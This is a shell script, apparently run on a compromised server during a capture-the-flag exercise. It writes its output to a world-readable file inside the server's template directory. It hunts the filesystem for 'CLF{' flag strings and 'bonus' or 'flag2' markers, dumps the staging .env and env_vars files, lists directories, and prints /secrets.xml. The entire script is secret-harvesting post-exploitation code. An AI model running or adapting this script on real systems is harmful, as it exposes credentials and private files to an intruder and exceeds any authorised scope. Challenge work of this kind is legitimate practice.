#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clfTS2.out
exec > $OUT 2>&1
chmod 644 $OUT
echo "RUN $(date +%s)"
echo "=== all flag/CLF/bonus patterns in filesystem ==="
# grep for CLF{, FLAG=, flag:, etc
grep -rhoE "CLF[\{A-Z_][^}\" ]{0,100}" /opt /etc /var /root /tmp /home 2>/dev/null | sort -u | head -20
echo
echo "--- grep for 'bonus' word ---"
grep -riE "bonus\|ex1-bonus\|ex1_bonus\|secondary\|part2\|flag2" /opt/out/instance 2>/dev/null | head -20
echo
echo "--- /opt/staging/env_vars and .env ---"
head -100 /opt/staging/.env 2>&1
head -100 /opt/staging/env_vars 2>&1
echo
echo "--- instance dir ---"
ls -laR /opt/staging/instance/ 2>&1 | head -40
echo
echo "--- any XML/JSON in /opt/staging ---"
find /opt/staging -name "*.xml" -o -name "*.json" 2>/dev/null | head
echo
echo "--- /secrets.xml again (full) ---"
cat /secrets.xml 2>&1
